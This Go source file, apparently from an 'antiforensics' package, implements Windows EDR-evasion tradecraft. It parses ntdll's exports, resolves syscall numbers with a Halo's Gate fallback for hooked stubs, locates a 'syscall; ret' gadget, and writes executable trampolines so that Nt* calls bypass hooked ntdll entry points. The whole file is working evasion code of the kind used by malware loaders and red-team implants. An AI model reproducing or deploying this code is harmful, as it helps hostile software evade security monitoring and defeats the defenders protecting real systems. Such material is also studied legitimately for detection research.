//go:build windows

package antiforensics

import (
	"encoding/binary"
	"fmt"
	"sort"
	"strings"
	"syscall"
	"unsafe"
)

// ntExport is one Nt* export of ntdll with its resolved SSN (when the stub
// still has the canonical prologue).
type ntExport struct {
	name string
	addr uintptr
	ssn  uint32
	ok   bool
}

// readU16 / readU32 read from the mapped ntdll image.
func readU16(p uintptr) uint16 { return *(*uint16)(addrToPtr(p)) }
func readU32(p uintptr) uint32 { return *(*uint32)(addrToPtr(p)) }

func cStringAt(p uintptr, max int) string {
	b := make([]byte, 0, 32)
	for i := 0; i < max; i++ {
		c := *(*byte)(addrToPtr(p + uintptr(i)))
		if c == 0 {
			break
		}
		b = append(b, c)
	}
	return string(b)
}

// ntdllExports parses ntdll's PE export directory and returns every Nt*
// export sorted by address. SSNs are extracted from the canonical stub
// prologue (4C 8B D1 B8 <ssn32>).
func ntdllExports() ([]ntExport, error) {
	if err := ntdll.Load(); err != nil {
		return nil, fmt.Errorf("load ntdll: %w", err)
	}
	base := ntdll.Handle()
	if base == 0 {
		return nil, fmt.Errorf("ntdll base is zero")
	}
	if readU16(base) != 0x5A4D {
		return nil, fmt.Errorf("bad DOS signature")
	}
	eLfanew := int32(readU32(base + 0x3C))
	nt := base + uintptr(eLfanew)
	if readU32(nt) != 0x00004550 {
		return nil, fmt.Errorf("bad PE signature")
	}
	opt := nt + 24
	if magic := readU16(opt); magic != 0x20B {
		return nil, fmt.Errorf("not PE32+ (magic=0x%x)", magic)
	}
	exportRVA := readU32(opt + 112)
	if exportRVA == 0 {
		return nil, fmt.Errorf("no export directory")
	}
	exp := base + uintptr(exportRVA)
	numNames := readU32(exp + 24)
	addrFuncs := base + uintptr(readU32(exp+28))
	addrNames := base + uintptr(readU32(exp+32))
	addrOrd := base + uintptr(readU32(exp+36))

	out := make([]ntExport, 0, 2048)
	for i := uint32(0); i < numNames; i++ {
		nameRVA := readU32(addrNames + uintptr(i)*4)
		name := cStringAt(base+uintptr(nameRVA), 256)
		if !strings.HasPrefix(name, "Nt") {
			continue
		}
		ord := readU16(addrOrd + uintptr(i)*2)
		funcRVA := readU32(addrFuncs + uintptr(ord)*4)
		addr := base + uintptr(funcRVA)
		ssn, ok := ssnFromStub(addr)
		out = append(out, ntExport{name: name, addr: addr, ssn: ssn, ok: ok})
	}
	sort.Slice(out, func(i, j int) bool { return out[i].addr < out[j].addr })
	return out, nil
}

// ssnFromStub extracts the SSN from the canonical ntdll syscall stub:
//
//	4C 8B D1        mov r10, rcx
//	B8 xx xx xx xx  mov eax, SSN
func ssnFromStub(addr uintptr) (uint32, bool) {
	b := readBytesAt(addr, 8)
	if b[0] != 0x4C || b[1] != 0x8B || b[2] != 0xD1 || b[3] != 0xB8 {
		return 0, false
	}
	return binary.LittleEndian.Uint32(b[4:8]), true
}

// haloSSN implements the Halo's Gate fallback: when the target stub is hooked
// (pattern mismatch), scan adjacent exports in address order and derive the
// SSN from the neighbour's SSN plus the index delta.
func haloSSN(exports []ntExport, idx int) (uint32, bool) {
	for d := 1; d < len(exports); d++ {
		if j := idx + d; j < len(exports) && exports[j].ok {
			return exports[j].ssn - uint32(d), true
		}
		if j := idx - d; j >= 0 && exports[j].ok {
			return exports[j].ssn + uint32(d), true
		}
	}
	return 0, false
}

// ResolveSSN returns the system service number for an ntdll Nt* export,
// falling back to Halo's Gate neighbour scanning when the stub is hooked.
func ResolveSSN(name string) (uint32, error) {
	exports, err := ntdllExports()
	if err != nil {
		return 0, err
	}
	for i, e := range exports {
		if e.name != name {
			continue
		}
		if e.ok {
			return e.ssn, nil
		}
		if ssn, ok := haloSSN(exports, i); ok {
			return ssn, nil
		}
		return 0, fmt.Errorf("%s is hooked and no neighbour SSN was found", name)
	}
	return 0, fmt.Errorf("%s not exported by ntdll", name)
}

// FindSyscallGadget locates a `syscall; ret` (0F 05 C3) sequence inside
// ntdll's Nt* stubs.
func FindSyscallGadget() (uintptr, error) {
	exports, err := ntdllExports()
	if err != nil {
		return 0, err
	}
	for _, e := range exports {
		if !e.ok {
			continue
		}
		mem := readBytesAt(e.addr, 32)
		for i := 0; i+2 < len(mem); i++ {
			if mem[i] == 0x0F && mem[i+1] == 0x05 && mem[i+2] == 0xC3 {
				return e.addr + uintptr(i), nil
			}
		}
	}
	return 0, fmt.Errorf("syscall; ret gadget not found in ntdll")
}

// buildSyscallStub emits:
//
//	4C 8B D1            mov r10, rcx
//	B8 <ssn32>          mov eax, SSN
//	49 BB <gadget64>    mov r11, gadget
//	41 FF E3            jmp r11
func buildSyscallStub(ssn uint32, gadget uintptr) []byte {
	code := make([]byte, 0, 21)
	code = append(code, 0x4C, 0x8B, 0xD1)
	code = append(code, 0xB8)
	code = appendU32(code, ssn)
	code = append(code, 0x49, 0xBB)
	code = appendU64(code, uint64(gadget))
	code = append(code, 0x41, 0xFF, 0xE3)
	return code
}

// IndirectSyscallStub allocates an executable trampoline that performs the
// syscall for the named Nt* function without going through ntdll's entry.
// The caller owns the returned page and should release it with
// FreeIndirectStub.
func IndirectSyscallStub(name string) (uintptr, error) {
	ssn, err := ResolveSSN(name)
	if err != nil {
		return 0, err
	}
	gadget, err := FindSyscallGadget()
	if err != nil {
		return 0, err
	}
	mem, _, verr := procVirtualAlloc.Call(0, 4096, memCommit|memReserve, syscall.PAGE_EXECUTE_READWRITE)
	if mem == 0 {
		return 0, fmt.Errorf("VirtualAlloc failed: %v", verr)
	}
	code := buildSyscallStub(ssn, gadget)
	copy(codeBytes(mem, len(code)), code)
	// Drop write access once the stub is written.
	var old uint32
	procVirtualProtect.Call(mem, 4096, syscall.PAGE_EXECUTE_READ, uintptr(unsafe.Pointer(&old)))
	return mem, nil
}

// FreeIndirectStub releases a page returned by IndirectSyscallStub.
func FreeIndirectStub(stub uintptr) {
	if stub != 0 {
		procVirtualFree.Call(stub, 0, memRelease)
	}
}

// CallNt invokes an Nt* function through an indirect syscall trampoline.
func CallNt(name string, args ...uintptr) (uintptr, error) {
	stub, err := IndirectSyscallStub(name)
	if err != nil {
		return 0, err
	}
	defer FreeIndirectStub(stub)
	r, _, _ := syscall.SyscallN(stub, args...)
	return r, nil
}
